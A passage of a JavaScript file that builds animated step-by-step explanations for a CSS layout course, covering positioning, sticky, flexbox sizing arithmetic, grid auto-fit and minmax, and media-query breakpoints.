                    step(css, {}, layoutStageSVG(760, 116, "360px phone", [{ x: 40, y: 34, w: 300, h: 40, label: "card: 360px", state: "n-idle" }, { x: 60, y: 42, w: 650, h: 24, label: "https://hooks.acme.internal/v2/events/0x9f8a7b6c5d4e3f2a1b", state: "n-out" }]), "The URL has no good break point, so it sticks out of the <code>360px</code> screen and the page scrolls sideways."),
                    step(css, {}, factRow("defects", [{ t: "overlapping title", c: "is-bad" }, { t: "lonely word", c: "is-bad" }, { t: "too-long lines", c: "is-bad" }, { t: "overflowing URL", c: "is-bad" }]), "Four defects, and each one shows only at certain widths, so a quick test on one laptop can miss them."),
                    step(css, { 0: "is-out" }, factRow("repair", [{ t: "unitless line-height" }, { t: "balance" }, { t: "65ch" }, { t: "break-word" }]), "<b>Conclusion.</b> A pixel line height and unlimited prose break reading on both wide and narrow screens. Each defect has its own one-line CSS fix."),
                ]);
            }
            const css = [".prose-clean { line-height: 1.65;", "  overflow-wrap: break-word }", ".prose-clean h1 { line-height: 1.15;", "  max-inline-size: 26ch; text-wrap: balance }", ".prose-clean p { max-inline-size: 65ch;", "  text-wrap: pretty }"];
            return buildTraceFrames([
                step(css, {}, factRow("to fix", [{ t: "overlapping title", c: "is-bad" }, { t: "lonely word", c: "is-bad" }, { t: "too-long lines", c: "is-bad" }, { t: "overflowing URL", c: "is-bad" }]), "The same article, with four layout defects to repair."),
                step(css, { 0: "is-act" }, factRow("line box", [{ t: "p: 1.65 x 16 = 26.4px", c: "is-done" }, { t: "h1: 1.65 x 40 = 66px", c: "is-done" }]), "A unitless <code>1.65</code> scales with each font size, so the title can no longer be crushed."),
                step(css, { 2: "is-act" }, pair("h1: 40px x 1.15 = 46px line box", "Designing Idempotent Webhook Consumers at", "Scale", "n-cmp"), "Tighten the title to <code>1.15</code>, a <code>46px</code> line box. There is no overlap, but one word can still be left alone."),
                step(css, { 3: "is-act" }, pair("max-inline-size: 26ch + text-wrap: balance", "Designing Idempotent Webhook", "Consumers at Scale", "n-done"), "<code>26ch</code> limits the title width and <code>balance</code> shares the words evenly between the lines."),
                step(css, { 4: "is-act" }, layoutStageSVG(760, 116, "1440px desktop", [{ x: 30, y: 34, w: 420, h: 40, label: "paragraph capped at 65ch", state: "n-done" }]), "The paragraph stops growing at <code>65ch</code>, however wide the monitor is."),
                step(css, { 5: "is-act" }, factRow("last line of a paragraph", [{ t: "before: one stray word", c: "is-cmp" }, { t: "after: several words", c: "is-done" }]), "<code>text-wrap: pretty</code> adjusts paragraph breaks to avoid a single word on the last line. Browsers without it just wrap normally."),
                step(css, { 1: "is-act" }, layoutStageSVG(760, 140, "360px phone", [{ x: 180, y: 34, w: 400, h: 34, label: "https://hooks.acme.internal/v2/events/", state: "n-done" }, { x: 180, y: 76, w: 400, h: 34, label: "0x9f8a7b6c5d4e3f2a1b0c9d8e7f6a5b4c", state: "n-done" }]), "<code>overflow-wrap: break-word</code> breaks the long URL only because it cannot fit on a line. Normal words are not split."),
                step(css, { 0: "is-done", 3: "is-done", 4: "is-done" }, factRow("result", [{ t: "no overlap", c: "is-done" }, { t: "balanced title", c: "is-done" }, { t: "65ch lines", c: "is-done" }, { t: "no sideways scroll", c: "is-done" }]), "<b>Conclusion.</b> Unitless line height, <code>text-wrap</code>, a <code>ch</code> width limit and <code>break-word</code> make one article readable on phones and large monitors."),
            ]);
        },
    };

    /* ======================================================================
       UNIT 3 — BASIC: EVERYDAY LAYOUT, RESPONSIVENESS & RECAP (Topics 11–15)
       ====================================================================== */

    VIZ["t11-positioning-modes"] = {
        title: "CSS Positioning Modes: static, relative, absolute, fixed & sticky",
        legend: [["lg-idle", "normal flow"], ["lg-act", "positioned element"], ["lg-cmp", "containing anchor / ghost slot"], ["lg-done", "pinned"]],
        build() {
            const box = (x, y, w, h, label, state = "n-idle") => ({ x, y, w, h, label, state });
            const pic = (title, boxes, captions = []) => layoutStageSVG(760, 196, title, boxes, captions);
            const three = (b) => [box(40, 60, 200, 52, "Box A"), ...b, box(480, 60, 200, 52, "Box C")];
            const card = (state, extra) => [box(40, 40, 420, 130, "", state), ...extra];
            return buildTraceFrames([
                { stage: pic("position: static (default)", three([box(260, 60, 200, 52, "Box B")])), note: "<code>static</code> boxes sit in normal flow. <code>top</code>, <code>left</code> and <code>z-index</code> do nothing on them (flex and grid items still honour <code>z-index</code>)." },
                { stage: pic("position: relative; top: -14px; left: 16px", three([box(260, 60, 200, 52, "slot kept", "n-cmp"), box(276, 46, 200, 52, "Box B moved", "n-act")])), note: "<code>relative</code> nudges the drawing of Box B. Its original slot stays reserved, so A and C do not move." },
                { stage: pic("A badge inside a card", card("n-idle", [box(70, 90, 200, 44, "card body text"), box(290, 90, 130, 44, ".badge")]), [{ x: 600, y: 100, text: "badge still in flow" }]), note: "Next, a <code>.badge</code> that should sit in the top right corner of its card. At first it is in normal flow." },
                { stage: pic("position: absolute; top: 8px; right: 8px (card not positioned)", [...card("n-idle", [box(70, 90, 200, 44, "card body text")]), box(620, 34, 110, 28, ".badge", "n-out")]), note: "With <code>absolute</code> the badge leaves the flow. No ancestor is positioned, so it measures from the page's initial containing block and flies to the page corner." },
                { stage: pic(".card { position: relative }", card("n-cmp", [box(70, 90, 200, 44, "card body text"), box(340, 48, 110, 28, ".badge", "n-act")]), [{ x: 600, y: 100, text: "card is the anchor" }]), note: "Give the card <code>position: relative</code>. It becomes the containing block, and the badge pins <code>8px</code> inside its top right corner." },
                { stage: pic("position: sticky; top: 16px (before scrolling)", [box(40, 100, 180, 44, "aside.toc", "n-act"), box(240, 40, 480, 130, "main")], [{ x: 130, y: 60, text: "content above" }]), note: "<code>sticky</code> starts in normal flow. The sidebar scrolls with the page like any other box." },
                { stage: pic("Scrolled: toc reaches 16px from the top", [box(40, 52, 180, 44, "toc: stuck", "n-done"), box(240, 34, 480, 140, "main keeps scrolling", "n-act")], [{ x: 130, y: 44, text: "16px" }]), note: "When its top reaches <code>16px</code>, it stops there while the content keeps moving. It only sticks inside its parent box." },
                { stage: pic("Parent ends: toc leaves with it", [box(40, 34, 180, 30, "toc leaving", "n-idle"), box(240, 34, 480, 40, "end of parent"), box(40, 100, 680, 60, "next section")]), note: "At the bottom of the parent, the sidebar has no more room and scrolls away with it." },
                { stage: pic("position: fixed", [box(40, 40, 680, 90, "page scrolls underneath"), box(540, 134, 180, 36, "chat button", "n-done")]), note: "<code>fixed</code> leaves the flow and pins to the viewport. It stays put while the whole page scrolls." },
                { stage: pic("Ancestor has transform: fixed is trapped", [...card("n-out", [box(280, 118, 160, 36, "chat button", "n-act")])], [{ x: 600, y: 100, text: "pinned to the parent" }]), note: "<b>Conclusion.</b> <code>relative</code> anchors <code>absolute</code> children and <code>sticky</code> pins inside its parent. <code>fixed</code> uses the viewport unless an ancestor has <code>transform</code>, <code>filter</code> or <code>backdrop-filter</code>." },
            ]);
        },
    };

    VIZ["q11-sticky-debug"] = {
        title: "Why position: sticky Fails: Ancestor overflow: hidden + Grid Stretch",
        legend: [["lg-out", "sticky broken"], ["lg-done", "sticks cleanly @ top: 24px"], ["lg-act", "diagnosing"]],
        options: [
            { value: "fixed", label: "Optimal: overflow-x: clip + align-self: start" },
            { value: "broken", label: "Baseline: overflow: hidden + Stretched 3000px Aside" },
        ],
        build(opt = "fixed") {
            const step = (css, marks, pic, note) => ({ stage: stackHTML(codeHTML(css, marks), pic), note });
            const track = (title, tocH, tocY, tocLabel, state) =>
                layoutStageSVG(760, 196, title, [
                    { x: 40, y: tocY, w: 190, h: tocH, label: tocLabel, state },
                    { x: 250, y: 34, w: 460, h: 140, label: "main: 3000px article", state: "n-idle" },
                ]);
            const chain = (wrapCls, text) => factRow("ancestors of .toc", [{ t: ".toc" }, { t: ".docs-grid" }, { t: text, c: wrapCls }, { t: "window scroll" }]);
            if (opt === "broken") {
                const css = [".page-shell-bug { overflow: hidden }", ".docs-grid { display: grid;", "  grid-template-columns: 240px minmax(0, 1fr) }", ".toc-bug { position: sticky; top: 24px }"];
                return buildTraceFrames([
                    step(css, { 3: "is-act" }, track("Goal: keep the table of contents in view", 50, 34, ".toc", "n-act"), "The sidebar has <code>position: sticky; top: 24px</code>. It should stay on screen while the <code>3000px</code> article scrolls."),
                    step(css, { 3: "is-act" }, track("Scroll down 400px", 30, 34, "gone", "n-out"), "It does not. The sidebar scrolls away as if it were <code>static</code>, and the console shows no error."),
                    step(css, { 0: "is-act" }, chain("is-bad", ".page-shell overflow: hidden"), "Look up the ancestors. <code>.page-shell</code> has <code>overflow: hidden</code>, which makes it a scroll container."),
                    step(css, { 0: "is-cmp", 3: "is-cmp" }, chain("is-bad", "sticky follows THIS box"), "Sticky works against the nearest scroll container. This one never scrolls, so the threshold of <code>24px</code> is never reached."),
                    step(css, { 1: "is-act", 2: "is-act" }, track("Second problem: grid stretches the item", 140, 34, ".toc: 3000px tall", "n-out"), "Even without that wrapper there is a second fault. Grid items default to <code>align-self: stretch</code>, so <code>.toc</code> is as tall as the article."),
                    step(css, { 3: "is-cmp" }, factRow("room to move", [{ t: "row 3000 - toc 3000 = 0px", c: "is-bad" }]), "A sticky box can only move inside its parent track. With no spare height it has nowhere to slide."),
                    step(css, { 0: "is-out" }, factRow("fix only one culprit", [{ t: "fix overflow only: still stretched", c: "is-bad" }, { t: "fix stretch only: still trapped", c: "is-bad" }]), "Both faults stop sticky on their own, so fixing one and testing looks like the fix did not work."),
                    step(css, { 0: "is-out", 3: "is-out" }, factRow("checklist", [{ t: "a threshold such as top", c: "is-done" }, { t: "ancestor overflow", c: "is-act" }, { t: "align-self in grid or flex", c: "is-act" }]), "<b>Conclusion.</b> When <code>sticky</code> refuses to stick, check every ancestor's <code>overflow</code> and whether the sticky item is stretched."),
                ]);
            }
            const css = [".page-shell-clean { overflow-x: clip }", ".toc-clean {", "  position: sticky; top: 24px;", "  align-self: start;", "  max-block-size: calc(100dvh - 48px);", "  overflow-y: auto }"];
            return buildTraceFrames([
                step(css, {}, track("Before: stretched and trapped", 140, 34, ".toc: 3000px tall", "n-out"), "Start with the broken page: the wrapper uses <code>overflow: hidden</code> and the sidebar is stretched to the full row."),
                step(css, { 0: "is-act" }, chain("is-done", "overflow-x: clip"), "Change <code>hidden</code> to <code>clip</code>. It still cuts off the decorative glow but creates no scroll container, so sticky follows the window again."),
                step(css, { 3: "is-act" }, track("align-self: start", 60, 34, ".toc: 320px", "n-act"), "<code>align-self: start</code> shrinks the sidebar to its content height, <code>320px</code> here. Now it has <code>3000 - 320 = 2680px</code> to travel."),
                step(css, { 2: "is-act" }, track("Top of the page", 50, 34, ".toc (in flow)", "n-act"), "At the top of the page the sidebar sits in its normal grid place."),
                step(css, { 2: "is-done" }, track("Scrolled 400px: pinned 24px from the top", 50, 50, ".toc pinned", "n-done"), "After scrolling, its top stays <code>24px</code> from the viewport top while the article moves."),
                step(css, { 4: "is-act", 5: "is-act" }, factRow("50 links, short screen", [{ t: "height capped at 100dvh - 48px", c: "is-act" }, { t: "scrolls inside itself", c: "is-done" }]), "A very long list could be taller than the screen. <code>max-block-size</code> with <code>overflow-y: auto</code> keeps every link reachable."),
                step(css, { 2: "is-done" }, track("End of the article", 50, 124, ".toc leaves", "n-idle"), "At the end of the grid row the sidebar stops at the bottom and scrolls away with the article, not over the footer."),
                step(css, { 0: "is-done", 3: "is-done" }, factRow("result", [{ t: "no scroll container", c: "is-done" }, { t: "room to slide", c: "is-done" }, { t: "pins at 24px", c: "is-done" }]), "<b>Conclusion.</b> <code>overflow-x: clip</code> on the wrapper and <code>align-self: start</code> on the item fix sticky. Add a height cap for long lists."),
            ]);
        },
    };

    VIZ["t12-flexbox-math"] = {
        title: "Flexbox Space Distribution: Positive flex-grow vs Weighted flex-shrink",
        legend: [["lg-act", "calculating delta"], ["lg-done", "resolved pixel width"], ["lg-cmp", "initial flex-basis"]],
        options: [
            { value: "grow", label: "Positive Space (600px Row, grow 1 : 3)" },
            { value: "shrink", label: "Overflow Shrink (300px Row, Weighted by Basis!)" },
        ],
        build(opt = "grow") {
            const shrink = opt === "shrink";
            const bases = shrink ? [200, 300] : [100, 100];
            const cont = shrink ? 300 : 600;
            /* widths in CSS px are drawn at 1.1x so that a 600px row fills the picture */
            const row = (title, widths, labels, state, extra = []) => {
                let x = 40;
                const boxes = widths.map((w, i) => {
                    const b = { x, y: 40, w: w * 1.1 - 4, h: 46, label: labels[i], state: Array.isArray(state) ? state[i] : state };
                    x += w * 1.1;
                    return b;
                });
                return layoutStageSVG(760, 140, title, [...boxes, ...extra], [{ x: 40 + cont * 1.1, y: 108, text: `container ends at ${cont}px`, anchor: shrink ? "middle" : "end" }]);
            };
            const step = (pic, label, items, note) => ({ stage: stackHTML(pic, factRow(label, items)), note });
            if (shrink) {
                const basisRow = row("Start: flex-basis sizes in a 300px row", bases, ["A 200px", "B 300px"], "n-cmp");
                return buildTraceFrames([
                    step(basisRow, "setup", [{ t: "A: basis 200, shrink 1" }, { t: "B: basis 300, shrink 1" }], "A <code>300px</code> row holds A with <code>flex-basis: 200px</code> and B with <code>300px</code>. Both have <code>flex-shrink: 1</code>."),
                    step(basisRow, "free space", [{ t: "300 - (200 + 300)", c: "is-act" }, { t: "= -200px", c: "is-bad" }], "The bases add up to <code>500px</code>. The row is <code>200px</code> too small, so the items must give up <code>200px</code> together."),
                    step(row("Naive guess: each loses 100px", [100, 200], ["A 100", "B 200"], "n-out"), "naive split", [{ t: "A lost 50%", c: "is-bad" }, { t: "B lost 33%", c: "is-bad" }], "Splitting it <code>100 / 100</code> would take half of A but only a third of B. Flexbox does not do this."),
                    step(basisRow, "weights", [{ t: "A: 1 x 200 = 200", c: "is-act" }, { t: "B: 1 x 300 = 300", c: "is-act" }, { t: "sum 500" }], "The shrink weight is <code>flex-shrink x flex-basis</code>: <code>200</code> for A and <code>300</code> for B."),
                    step(row("A gives up 200/500 = 40% of the overflow", [120, 300], ["A 120", "B 300"], ["n-done", "n-cmp"]), "A", [{ t: "40% of 200 = 80px", c: "is-act" }, { t: "200 - 80 = 120px", c: "is-done" }], "A takes <code>40%</code> of the missing <code>200px</code>: it loses <code>80px</code> and becomes <code>120px</code>."),
                    step(row("B gives up 300/500 = 60%", [120, 180], ["A 120", "B 180"], "n-done"), "B", [{ t: "60% of 200 = 120px", c: "is-act" }, { t: "300 - 120 = 180px", c: "is-done" }], "B takes <code>60%</code>: it loses <code>120px</code> and becomes <code>180px</code>."),
                    step(row("Check: 120 + 180 = 300", [120, 180], ["A 120", "B 180"], "n-done"), "each shrank by", [{ t: "A: 80 / 200 = 40%", c: "is-done" }, { t: "B: 120 / 300 = 40%", c: "is-done" }], "The row fits exactly. Both items lost the same share of their own size, so the small one is not crushed first."),
                    step(row("min-width: auto can stop the shrink", [200, 180], ["A: long nowrap text", "B"], ["n-out", "n-cmp"]), "floor", [{ t: "min-width: auto", c: "is-bad" }, { t: "fix: min-width: 0", c: "is-done" }], "If A holds one unbreakable string, its default <code>min-width: auto</code> stops it at that content width and the row overflows. <code>min-width: 0</code> removes the floor."),
                    step(row("Resolved row", [120, 180], ["A = 120px", "B = 180px"], "n-done"), "rule", [{ t: "weight = shrink x basis", c: "is-done" }], "<b>Conclusion.</b> Missing space is removed in proportion to <code>flex-shrink x flex-basis</code>, down to each item's minimum width."),
                ]);
            }
            const basisRow = row("Start: both items at flex-basis 100px", bases, ["A 100", "B 100"], "n-cmp");
            return buildTraceFrames([
                step(basisRow, "setup", [{ t: "A: basis 100, grow 1" }, { t: "B: basis 100, grow 3" }], "A <code>600px</code> row holds two items with <code>flex-basis: 100px</code>. A has <code>flex-grow: 1</code>, B has <code>3</code>."),
                step(row("Free space is what is left over", bases, ["A 100", "B 100"], "n-cmp", [{ x: 260, y: 40, w: 440, h: 46, label: "+400px free", state: "n-act" }]), "free space", [{ t: "600 - (100 + 100) = +400px", c: "is-act" }], "First the bases are reserved: <code>200px</code>. That leaves <code>400px</code> of positive free space."),
                step(basisRow, "grow units", [{ t: "1 + 3 = 4", c: "is-act" }, { t: "1 unit = 400 / 4 = 100px", c: "is-done" }], "Add the grow factors: <code>4</code> shares. Each share is worth <code>100px</code>."),
                step(row("A takes 1 share", [200, 100], ["A 200", "B 100"], ["n-done", "n-cmp"], [{ x: 370, y: 40, w: 330, h: 46, label: "300px free", state: "n-act" }]), "A", [{ t: "100 + 1 x 100 = 200px", c: "is-done" }], "A receives one share and becomes <code>200px</code>."),
                step(row("B takes 3 shares", [200, 400], ["A 200", "B 400"], "n-done"), "B", [{ t: "100 + 3 x 100 = 400px", c: "is-done" }], "B receives three shares and becomes <code>400px</code>. The row is full."),
                step(row("Note: B is 2x as wide as A, not 3x", [200, 400], ["A: +100", "B: +300"], "n-done"), "ratio", [{ t: "extra space 1 : 3", c: "is-done" }, { t: "final widths 1 : 2", c: "is-cmp" }], "<code>flex-grow</code> splits only the extra space, not the final width. The basis is added on top."),
                step(row("flex: 1 and flex: 3 (basis 0)", [150, 450], ["A 150", "B 450"], "n-done"), "basis 0%", [{ t: "600 / 4 = 150 per share", c: "is-act" }, { t: "150 and 450", c: "is-done" }], "With <code>flex: 1</code> and <code>flex: 3</code> the basis is <code>0%</code>, so all <code>600px</code> is shared and the widths really are <code>1 : 3</code>."),
                step(row("flex-grow: 0 (default)", bases, ["A 100", "B 100"], "n-cmp"), "default", [{ t: "400px stays empty", c: "is-cmp" }], "The default <code>flex-grow</code> is <code>0</code>: items do not stretch and the <code>400px</code> stays empty."),
                step(row("Resolved: grow 1 and 3", [200, 400], ["A = 200px", "B = 400px"], "n-done"), "rule", [{ t: "width = basis + share of free space", c: "is-done" }], "<b>Conclusion.</b> Extra space is divided by <code>flex-grow</code> and added to each basis. Use <code>flex: 1</code> on all items for equal widths."),
            ]);
        },
    };

    VIZ["q12-flex-min-width-zero"] = {
        title: "The #1 Flexbox Bug: Ellipsis Blowout vs min-inline-size: 0",
        legend: [["lg-out", "545px blowout + crushed icon"], ["lg-done", "320px locked + crisp ellipsis"], ["lg-act", "fixing"]],
        options: [
            { value: "fixed", label: "Optimal: min-inline-size: 0 + flex-shrink: 0" },
            { value: "blowout", label: "Baseline: Default min-width: auto Blowout!" },
        ],
        build(opt = "fixed") {
            if (opt === "blowout") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Setup", [{ t: "320px .file-row -> [20px SVG] + [.file-meta > span.nowrap] + [Download]", c: "is-act" }]),
                        note: "Initial scene: <code>.file-name</code> inside <code>.file-meta</code> has <code>white-space: nowrap; overflow: hidden; text-overflow: ellipsis;</code>.",
                    },
                    {
                        stage: rowHTML("Spec Trap", [{ t: ".file-meta defaults to min-width: auto === min-content (460px filename!)", c: "is-out" }]),
                        note: "Step 1: Flexbox sets default <code>min-width: auto</code>, forbidding <code>.file-meta</code> from shrinking narrower than its <code>460px</code> unbreakable child!",
                    },
                    {
                        stage: layoutStageSVG(760, 132, "320px Card Blown Out to 545px + SVG Crushed to 0px!", [
                            { x: 30, y: 40, w: 24, h: 48, label: "0px", state: "n-out" },
                            { x: 60, y: 40, w: 540, h: 48, label: "production-heap-snapshot-2026-12-11-eu-west.heapsnapshot", state: "n-out" },
                            { x: 606, y: 40, w: 120, h: 48, label: "Download", state: "n-out" },
                        ]),
                        note: "Step 2: Because <code>.file-meta</code> stays <code>460px</code> wide, <code>.file-name</code> never overflows its immediate parent, so <code>ellipsis</code> never triggers!",
                    },
                    {
                        stage: rowHTML("diagnosis", [{ t: "Unprotected SVG (flex-shrink:1) squashes while min-width:auto blocks truncation", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Always set <code>min-inline-size: 0</code> on text flex items and <code>flex-shrink: 0</code> on icons.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Step 1: Guard Icon & CTA", [{ t: ".file-icon, .file-btn { flex-shrink: 0 }", c: "is-act" }]),
                    note: "Step 1: Protect fixed-width iconography (<code>20px</code>) and the <code>Download</code> button from compression.",
                },
                {
                    stage: rowHTML("Step 2: Unlock Flex Floor", [{ t: ".file-meta { flex: 1; min-inline-size: 0 }", c: "is-act" }]),
                    note: "Step 2: <code>min-inline-size: 0</code> lowers <code>.file-meta</code>'s shrink floor from <code>460px</code> down to <code>0px</code>!",
                },
                {
                    stage: rowHTML("Step 3: Ellipsis Engages", [{ t: ".file-meta shrinks to 196px -> child .file-name truncates cleanly at 196px!", c: "is-done" }]),
                    note: "Step 3: Now that <code>.file-meta</code> is constrained to <code>196px</code>, <code>overflow: hidden; text-overflow: ellipsis</code> activates.",
                },
                {
                    stage: layoutStageSVG(760, 132, "Locked 320px Card: Crisp 20px Icon + Truncated Filename + Button Inside!", [
                        { x: 40, y: 40, w: 56, h: 48, label: "20px", state: "n-done" },
                        { x: 104, y: 40, w: 260, h: 48, label: "production-heap-snap...", state: "n-done" },
                        { x: 372, y: 40, w: 112, h: 48, label: "Download", state: "n-done" },
                    ]),
                    note: "<b>Conclusion.</b> <code>min-inline-size: 0</code> on text flex items is mandatory whenever inner children truncate or scroll horizontally.",
                },
            ]);
        },
    };

    VIZ["t13-grid-autofit"] = {
        title: "CSS Grid repeat(auto-fill vs auto-fit, minmax(220px, 1fr)) With 2 Items",
        legend: [["lg-done", "active card track"], ["lg-cmp", "empty preserved slot"], ["lg-act", "solving tracks"]],
        options: [
            { value: "auto-fit", label: "auto-fit (Collapses Empty Tracks -> 472px Cards)" },
            { value: "auto-fill", label: "auto-fill (Keeps 4 Tracks -> 228px Cards + 2 Empty)" },
        ],
        build(opt = "auto-fit") {
            if (opt === "auto-fill") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("1. Measure Container", [{ t: "Container = 960px | gap = 16px | min = 220px", c: "is-act" }]),
                        note: "Step 1: Grid solver measures available inline space (<code>960px</code>) against minimum column + gap (<code>220 + 16 = 236px</code>).",
                    },
                    {
                        stage: rowHTML("2. Max Column Count", [{ t: "floor((960 + 16) / 236) = 4 explicit column tracks generated", c: "is-act" }]),
                        note: "Step 2: Four tracks fit without violating the <code>220px</code> minimum (<code>4 × 220 + 3 × 16 = 928px &lt;= 960px</code>).",
                    },
                    {
                        stage: layoutStageSVG(760, 132, "3. auto-fill Preserves Empty Tracks 3 & 4 at Full 1fr Share (228px Each)", [
                            { x: 28, y: 40, w: 166, h: 54, label: "Card 1 (228px)", state: "n-done" },
                            { x: 206, y: 40, w: 166, h: 54, label: "Card 2 (228px)", state: "n-done" },
                            { x: 384, y: 40, w: 166, h: 54, label: "(empty 228px)", state: "n-cmp" },
                            { x: 562, y: 40, w: 166, h: 54, label: "(empty 228px)", state: "n-cmp" },
                        ]),
                        note: "Step 3: Even with only 2 cards in the DOM, <code>auto-fill</code> keeps tracks 3 & 4 open at <code>228px</code>.",
                    },
                    {
                        stage: rowHTML("Use Case", [{ t: "Ideal for photo/file grids where 2 items should stay compact left-aligned tiles", c: "is-done" }]),
                        note: "<b>Conclusion.</b> <code>auto-fill</code> maintains uniform multi-column tile sizing even when a filtered result set has only 1–2 items.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("1. Measure Container", [{ t: "Container = 960px | gap = 16px | min = 220px -> 4 candidate tracks", c: "is-act" }]),
                    note: "Step 1: Like <code>auto-fill</code>, <code>auto-fit</code> starts by computing <code>4</code> candidate tracks across <code>960px</code>.",
                },
                {
                    stage: rowHTML("2. Place DOM Items", [{ t: "Card 1 -> Col 1 | Card 2 -> Col 2 | Cols 3 & 4 are EMPTY", c: "is-act" }]),
                    note: "Step 2: Only 2 cards exist, leaving candidate tracks 3 and 4 completely empty.",
                },
                {
                    stage: rowHTML("3. Collapse Empty Tracks", [{ t: "auto-fit collapses empty Cols 3 & 4 to 0px width (and drops their gaps)!", c: "is-act" }]),
                    note: "Step 3: Empty tracks fold to <code>0px</code>, freeing all <code>960 - 16 = 944px</code> for the two occupied <code>1fr</code> tracks!",
                },
                {
                    stage: layoutStageSVG(760, 132, "4. Both Cards Stretch Cleanly to 472px Each (472 + 16 + 472 = 960px)", [
                        { x: 28, y: 40, w: 344, h: 54, label: "Card 1 (472px)", state: "n-done" },
                        { x: 388, y: 40, w: 344, h: 54, label: "Card 2 (472px)", state: "n-done" },
                    ]),
                    note: "<b>Conclusion.</b> <code>auto-fit</code> collapses empty tracks to <code>0px</code> so remaining cards expand evenly across the full container.",
                },
            ]);
        },
    };

    VIZ["q13-intrinsic-grid"] = {
        title: "Narrow Viewport Safety: minmax(240px, 1fr) vs minmax(min(100%, 240px), 1fr)",
        legend: [["lg-out", "20px horizontal overflow"], ["lg-done", "0px overflow at every width"], ["lg-act", "evaluating min()"]],
        options: [
            { value: "safe", label: "Optimal: minmax(min(100%, 240px), 1fr)" },
            { value: "overflow", label: "Baseline: minmax(240px, 1fr) at 220px Container" },
        ],
        build(opt = "safe") {
            if (opt === "overflow") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Desktop (960px)", [{ t: "minmax(240px, 1fr) -> 3 columns of 309px (looks fine!)", c: "is-done" }]),
                        note: "Step 1: On wide screens, bare <code>minmax(240px, 1fr)</code> appears to work normally.",
                    },
                    {
                        stage: rowHTML("200% Zoom / Split View", [{ t: "320px screen at 150% zoom + 20px padding -> inner container = 220px!", c: "is-act" }]),
                        note: "Step 2: User zooms text or opens a narrow mobile/split window where inner container width is <code>220px</code>.",
                    },
                    {
                        stage: layoutStageSVG(760, 132, "220px Container Forced to Hold 240px Track -> +20px Horizontal Scrollbar!", [
                            { x: 60, y: 40, w: 360, h: 52, label: "220px Container", state: "n-cmp" },
                            { x: 60, y: 40, w: 420, h: 52, label: "240px Rigid Track (+20px OVERFLOW!)", state: "n-out" },
                        ]),
                        note: "Step 3: Because <code>minmax(min, max)</code> gives <code>min</code> priority when <code>min &gt; max</code>, the column locks at <code>240px</code> and overflows!",
                    },
                    {
                        stage: rowHTML("WCAG 1.4.10 Failure", [{ t: "2-dimensional scrolling triggered on narrow zoomed viewports", c: "is-out" }]),
                        note: "<b>Conclusion.</b> Never pass an uncapped pixel literal as the minimum of <code>minmax(240px, 1fr)</code>.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("Formula", [{ t: "grid-template-columns: repeat(auto-fit, minmax(min(100%, 240px), 1fr))", c: "is-act" }]),
                    note: "Step 1: Replace bare <code>240px</code> with <code>min(100%, 240px)</code> as the track minimum.",
                },
                {
                    stage: rowHTML("At 960px Container", [{ t: "min(960px, 240px) = 240px -> 3 crisp multi-column tracks!", c: "is-done" }]),
                    note: "Step 2: Whenever container width exceeds <code>240px</code>, <code>240px</code> is smaller and acts as the column wrap threshold.",
                },
                {
                    stage: layoutStageSVG(760, 132, "At 220px Container: min(220px, 240px) = 220px -> 0.00px Overflow!", [
                        { x: 60, y: 40, w: 360, h: 52, label: "1 Column Track = 220px (100% fit!)", state: "n-done" },
                    ]),
                    note: "Step 3: Whenever container width drops below <code>240px</code>, <code>100%</code> becomes smaller and lowers the floor seamlessly!",
                },
                {
                    stage: rowHTML("Zero Media Queries", [{ t: "Overflow-proof from 160px watches through 3840px 4K displays", c: "is-done" }]),
                    note: "<b>Conclusion.</b> <code>repeat(auto-fit, minmax(min(100%, 240px), 1fr))</code> is the gold-standard intrinsic CSS Grid idiom.",
                },
            ]);
        },
    };

    VIZ["t14-media-queries"] = {
        title: "Media Queries Level 4 Range Syntax & rem Breakpoint Zoom Adaptation",
        legend: [["lg-out", "767.6px dead zone!"], ["lg-done", "watertight match"], ["lg-act", "evaluating"]],
        options: [
            { value: "range-rem", label: "Modern: Mobile-First + @media (width >= 48rem)" },
            { value: "dead-zone", label: "Legacy: max-width: 767px / min-width: 768px @ 767.6px" },
        ],
        build(opt = "range-rem") {
            if (opt === "dead-zone") {
                return buildTraceFrames([
                    {
                        stage: rowHTML("Split Query Anti-Pattern", [{ t: "@media (max-width: 767px)", c: "is-cmp" }, { t: "@media (min-width: 768px)", c: "is-cmp" }]),
                        note: "Step 1: Stylesheet partitions mobile and desktop rules across <code>767px</code> and <code>768px</code>.",
                    },
                    {
                        stage: rowHTML("125% OS Display Scale", [{ t: "960 physical px / 1.25 DPR = 767.6 CSS px!", c: "is-act" }]),
                        note: "Step 2: On a 125%-scaled Windows laptop window, CSS viewport width evaluates to fractional <code>767.6px</code>.",
                    },
                    {
                        stage: panesHTML([
                            { title: "max-width: 767px", items: [{ text: "767.6 <= 767 -> FALSE!", cls: "is-out" }] },
                            { title: "min-width: 768px", items: [{ text: "767.6 >= 768 -> FALSE!", cls: "is-out" }] },
                        ]),
                        note: "Step 3: Neither media query matches — the layout collapses into unstyled raw HTML blocks!",
                    },
                    {
                        stage: rowHTML("fix", [{ t: "Use mobile-first base CSS + @media (width >= 48rem) (or width < 48rem)", c: "is-done" }]),
                        note: "<b>Conclusion.</b> Level 4 range operators (<code>&lt;</code> and <code>&gt;=</code>) leave zero fractional sub-pixel gaps.",
                    },
                ]);
            }
            return buildTraceFrames([
                {
                    stage: rowHTML("1. Mobile-First Base", [{ t: ".shell { display: grid; gap: 1rem } (applies from 0px upward)", c: "is-done" }]),
                    note: "Step 1: Base CSS defines the clean single-column mobile stack with no upper media-query fence.",
                },
                {
                    stage: rowHTML("2. 16px Default Root", [{ t: "@media (width >= 48rem) -> 48 * 16px = 768px -> 800px tablet gets 2 cols", c: "is-done" }]),
                    note: "Step 2: At default <code>16px</code> font size, <code>48rem</code> upgrades an <code>800px</code> tablet to two columns.",
                },
                {
                    stage: rowHTML("3. 20px Large User Font", [{ t: "48rem = 48 * 20px = 960px -> 800px tablet stays spacious 1 column!", c: "is-done" }]),
                    note: "Step 3: Because <code>rem</code> inside <code>@media</code> tracks the user's browser default font size, large-text readers aren't crammed into narrow columns!",
                },
                {
